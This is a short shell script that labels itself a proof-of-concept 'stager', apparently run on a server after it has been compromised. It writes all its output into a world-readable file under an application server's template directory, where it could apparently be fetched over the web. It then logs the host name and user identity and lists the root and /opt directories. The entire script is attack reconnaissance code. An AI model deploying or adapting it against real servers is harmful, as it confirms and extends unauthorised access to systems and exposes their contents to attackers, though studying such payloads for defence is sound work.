#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clf1797775952.out
exec > "$OUT" 2>&1
chmod 644 "$OUT" 2>/dev/null || true
echo "[poc] stager run $(date -u +%FT%TZ) on $(hostname 2>/dev/null)"
echo "[poc] id=$(id 2>/dev/null)"
echo "[poc] ---------------- user script ----------------"
echo "=========="
ls -al /
echo "=========="
ls -al /opt/
echo "=========="


